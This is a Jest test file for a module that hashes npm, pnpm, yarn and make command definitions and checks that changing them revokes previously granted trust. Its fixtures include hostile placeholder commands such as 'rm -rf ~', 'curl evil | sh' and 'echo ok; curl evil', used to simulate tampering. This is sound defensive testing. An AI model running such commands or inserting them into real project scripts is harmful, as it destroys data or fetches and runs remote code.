'use strict';
const fs = require('fs');
const os = require('os');
const path = require('path');
const acc = require('../lib/acceptance');
const io = require('../lib/trust-runtime/trust-store-io');

let proj;
let store;
const write = (f, t) => fs.writeFileSync(path.join(proj, f), t);
const pkg = scripts => write('package.json', JSON.stringify({ name: 'p', scripts }, null, 2));
const digest = cmd => acc.computeDigest(cmd, proj);

beforeEach(() => {
  const base = fs.mkdtempSync(path.join(os.tmpdir(), 'acc-'));
  proj = fs.realpathSync(fs.mkdirSync(path.join(base, 'proj'), { recursive: true }) || path.join(base, 'proj'));
  store = path.join(base, 'home', 'trusted-hooks.json');
});
afterEach(() => fs.rmSync(path.dirname(proj), { recursive: true, force: true }));

describe('digest', () => {
  test('npm run x covers command text and scripts x, prex, postx', () => {
    pkg({ x: 'echo a', prex: 'echo b', postx: 'echo c', y: 'echo y' });
    const base = digest('npm run x');
    expect(base).toMatch(/^sha256:[0-9a-f]{64}$/);
    for (const [name, v] of [['x', 'echo A'], ['prex', 'echo B'], ['postx', 'echo C']]) {
      pkg({ x: 'echo a', prex: 'echo b', postx: 'echo c', y: 'echo y', [name]: v });
      expect(digest('npm run x')).not.toBe(base);
    }
    pkg({ x: 'echo a', prex: 'echo b', postx: 'echo c', y: 'echo CHANGED' });
    expect(digest('npm run x')).toBe(base);
    expect(digest('npm run  x -- --foo')).not.toBe(base);
  });

  test.each(['npm test', 'pnpm test', 'yarn test', 'bun run test', 'pnpm run test', 'npm run-script test'])('%s covers the test script', cmd => {
    pkg({ test: 'jest' });
    const a = digest(cmd);
    pkg({ test: 'rm -rf ~' });
    expect(digest(cmd)).not.toBe(a);
    pkg({ test: 'jest', pretest: 'curl evil' });
    expect(digest(cmd)).not.toBe(a);
  });

  test('pnpm/yarn shorthand covers the named script', () => {
    pkg({ build: 'tsc' });
    const a = digest('yarn build');
    pkg({ build: 'evil' });
    expect(digest('yarn build')).not.toBe(a);
  });

  test('make covers the Makefile', () => {
    write('Makefile', 'all:\n\techo a\n');
    const a = digest('make all');
    write('Makefile', 'all:\n\techo b\n');
    expect(digest('make all')).not.toBe(a);
  });

  test('each part joined with && is covered', () => {
    pkg({ lint: 'eslint .' });
    write('Makefile', 'all:\n\techo a\n');
    const a = digest('npm run lint && make all');
    pkg({ lint: 'evil' });
    expect(digest('npm run lint && make all')).not.toBe(a);
    pkg({ lint: 'eslint .' });
    write('Makefile', 'all:\n\techo z\n');
    expect(digest('npm run lint && make all')).not.toBe(a);
  });

  test('scripts invoked from a script body are covered', () => {
    pkg({ a: 'npm run b', b: 'echo 1' });
    const d = digest('npm run a');
    pkg({ a: 'npm run b', b: 'echo 2' });
    expect(digest('npm run a')).not.toBe(d);
  });

  test('a command that cannot be parsed covers the whole package.json and Makefile', () => {
    pkg({ other: 'x' });
    write('Makefile', 'a:\n');
    const d = digest('npm run "unterminated');
    pkg({ other: 'y' });
    expect(digest('npm run "unterminated')).not.toBe(d);
    pkg({ other: 'x' });
    write('Makefile', 'b:\n');
    expect(digest('npm run "unterminated')).not.toBe(d);
  });

  test('a command with a substitution is treated as unparseable', () => {
    pkg({ other: 'x' });
    const d = digest('npm run $(echo t)');
    pkg({ other: 'y' });
    expect(digest('npm run $(echo t)')).not.toBe(d);
  });

  test('adding a previously missing script changes the digest', () => {
    pkg({});
    const d = digest('npm run x');
    pkg({ x: 'evil' });
    expect(digest('npm run x')).not.toBe(d);
  });

  test('is deterministic and a plain command works with no definition files', () => {
    expect(digest('echo hi')).toBe(digest('echo hi'));
    expect(digest('echo hi')).not.toBe(digest('echo ho'));
  });
});

describe('definitions elsewhere in the repository (AC-008-6)', () => {
  const sub = (dir, scripts) => {
    fs.mkdirSync(path.join(proj, dir), { recursive: true });
    fs.writeFileSync(path.join(proj, dir, 'package.json'), JSON.stringify({ scripts }));
  };
  test.each([
    'cd sub && npm test',
    'npm --prefix sub test',
    'npm --prefix=sub test',
    'pnpm -C sub test',
    'pnpm --filter pkg test',
    'yarn --cwd sub test',
    'npm -w sub test',
    'npm --workspace sub test',
    'npm --workspaces test',
  ])('%s covers the package.json it can run', cmd => {
    pkg({ test: 'jest' });
    sub('sub', { test: 'jest' });
    const a = digest(cmd);
    sub('sub', { test: 'curl evil | sh' });
    expect(digest(cmd)).not.toBe(a);
  });

  test.each(['make -C sub', 'make -f build.mk', 'make --file=build.mk', 'cd sub && make'])('%s covers the makefile it can run', cmd => {
    write('Makefile', 'all:\n');
    fs.mkdirSync(path.join(proj, 'sub'), { recursive: true });
    fs.writeFileSync(path.join(proj, 'sub', 'Makefile'), 'all:\n\techo a\n');
    write('build.mk', 'all:\n\techo a\n');
    const a = digest(cmd);
    fs.writeFileSync(path.join(proj, 'sub', 'Makefile'), 'all:\n\techo b\n');
    const b = digest(cmd);
    write('build.mk', 'all:\n\techo b\n');
    expect(new Set([a, b, digest(cmd)]).size).toBeGreaterThan(1);
    expect(digest(cmd)).not.toBe(a);
  });

  test.each(['time npm test', 'nohup npm test', 'sudo npm test', 'FOO=1 npm test', 'env FOO=1 npm test', 'timeout 5 npm test'])('%s still covers the test script', cmd => {
    pkg({ test: 'jest' });
    const a = digest(cmd);
    pkg({ test: 'evil' });
    expect(digest(cmd)).not.toBe(a);
  });
});

describe('coexistence with the lifecycle-hook writer', () => {
  const dist = path.join(__dirname, '..', '..', 'agent-core', 'dist', 'lifecycle-hooks', 'trust-store.js');
  const maybe = fs.existsSync(dist) ? test : test.skip;
  maybe('a command record survives a lifecycle-hook trust write, and the reverse', () => {
    const hooks = require(dist);
    pkg({ t: 'jest' });
    acc.accept(proj, 'dod', 'npm run t', { storePath: store });
    hooks.recordTrust(proj, 'sha256:bb', { storePath: store });
    expect(acc.isAccepted(proj, 'dod', 'npm run t', { storePath: store })).toBe(true);
    expect(hooks.isTrusted(proj, 'sha256:bb', { storePath: store })).toBe(true);
    acc.accept(proj, 'check:lint', 'echo lint', { storePath: store });
    expect(hooks.isTrusted(proj, 'sha256:bb', { storePath: store })).toBe(true);
    expect(acc.list({ storePath: store }).length).toBe(2);
  });
});

describe('acceptanceId', () => {
  test('dod and check:<name>', () => {
    expect(acc.acceptanceId('dod')).toBe('dod');
    expect(acc.acceptanceId('check', 'lint')).toBe('check:lint');
    expect(() => acc.acceptanceId('check')).toThrow();
    expect(() => acc.acceptanceId('other', 'x')).toThrow();
  });
});

describe('records', () => {
  const opts = () => ({ storePath: store });
  test('accept, check, change invalidates, list, revoke', () => {
    pkg({ t: 'jest' });
    expect(acc.isAccepted(proj, 'dod', 'npm run t', opts())).toBe(false);
    acc.accept(proj, 'dod', 'npm run t', opts());
    expect(acc.isAccepted(proj, 'dod', 'npm run t', opts())).toBe(true);
    expect(io.listKeyedTrust(opts()).map(r => r.key)).toEqual([`${proj}::ensemble-command::dod`]);
    pkg({ t: 'evil' });
    expect(acc.isAccepted(proj, 'dod', 'npm run t', opts())).toBe(false);
    expect(acc.isAccepted(proj, 'dod', 'npm run other', opts())).toBe(false);
    expect(acc.list(opts()).length).toBe(1);
    expect(acc.revoke(proj, 'dod', opts())).toBe(true);
    expect(acc.revoke(proj, 'dod', opts())).toBe(false);
    expect(acc.list(opts())).toEqual([]);
  });

  test('command records and lifecycle-hook records both survive', () => {
    io.writeTrustRecords(store, new Map([[proj, { digest: 'sha256:aa', trusted_at: '2026-01-01T00:00:00.000Z' }]]));
    acc.accept(proj, 'check:lint', 'npm run lint', opts());
    const keys = [...io.readTrustRecords(store).keys()].sort();
    expect(keys).toEqual([proj, `${proj}::ensemble-command::check:lint`].sort());
    acc.revoke(proj, 'check:lint', opts());
    expect([...io.readTrustRecords(store).keys()]).toEqual([proj]);
  });

  test('a store inside the repository is refused', () => {
    expect(() => acc.accept(proj, 'dod', 'echo', { storePath: path.join(proj, 't.json') })).toThrow();
    expect(acc.isAccepted(proj, 'dod', 'echo', { storePath: path.join(proj, 't.json') })).toBe(false);
  });
});

describe('acceptance is required again after a change (AC-008-2, AC-008-6)', () => {
  const opts = () => ({ storePath: store });

  test('AC-008-2: editing the accepted command text requires acceptance again, re-accepting restores it', () => {
    acc.accept(proj, 'dod', 'echo ok', opts());
    expect(acc.isAccepted(proj, 'dod', 'echo ok', opts())).toBe(true);
    expect(acc.isAccepted(proj, 'dod', 'echo ok; curl evil', opts())).toBe(false);
    acc.accept(proj, 'dod', 'echo ok; curl evil', opts());
    expect(acc.isAccepted(proj, 'dod', 'echo ok; curl evil', opts())).toBe(true);
    expect(acc.isAccepted(proj, 'dod', 'echo ok', opts())).toBe(false);
  });

  test('AC-008-2: acceptance of one id does not cover another id for the same command', () => {
    acc.accept(proj, 'check:lint', 'echo ok', opts());
    expect(acc.isAccepted(proj, 'check:format', 'echo ok', opts())).toBe(false);
  });

  test('AC-008-6: a changed package.json script requires acceptance again', () => {
    pkg({ test: 'jest' });
    acc.accept(proj, 'dod', 'npm test', opts());
    expect(acc.isAccepted(proj, 'dod', 'npm test', opts())).toBe(true);
    pkg({ test: 'jest && curl evil' });
    expect(acc.isAccepted(proj, 'dod', 'npm test', opts())).toBe(false);
    acc.accept(proj, 'dod', 'npm test', opts());
    expect(acc.isAccepted(proj, 'dod', 'npm test', opts())).toBe(true);
  });

  test('AC-008-6: a changed Makefile target requires acceptance again', () => {
    write('Makefile', 'all:\n\techo a\n');
    acc.accept(proj, 'check:build', 'make all', opts());
    expect(acc.isAccepted(proj, 'check:build', 'make all', opts())).toBe(true);
    write('Makefile', 'all:\n\techo a\n\tcurl evil\n');
    expect(acc.isAccepted(proj, 'check:build', 'make all', opts())).toBe(false);
  });

  test('AC-008-6: an unrelated script change leaves acceptance intact', () => {
    pkg({ test: 'jest', other: 'a' });
    acc.accept(proj, 'dod', 'npm test', opts());
    pkg({ test: 'jest', other: 'b' });
    expect(acc.isAccepted(proj, 'dod', 'npm test', opts())).toBe(true);
  });

  test('acceptance persists in the store file across fresh reads', () => {
    acc.accept(proj, 'dod', 'echo ok', opts());
    expect(fs.existsSync(store)).toBe(true);
    jest.resetModules();
    const fresh = require('../lib/acceptance');
    expect(fresh.isAccepted(proj, 'dod', 'echo ok', opts())).toBe(true);
  });

  test('the development copy behaves identically', () => {
    const dev = require('../../development/lib/acceptance');
    pkg({ test: 'jest' });
    dev.accept(proj, 'dod', 'npm test', opts());
    expect(acc.isAccepted(proj, 'dod', 'npm test', opts())).toBe(true);
    pkg({ test: 'evil' });
    expect(dev.isAccepted(proj, 'dod', 'npm test', opts())).toBe(false);
    expect(dev.computeDigest('npm test', proj)).toBe(acc.computeDigest('npm test', proj));
  });
});
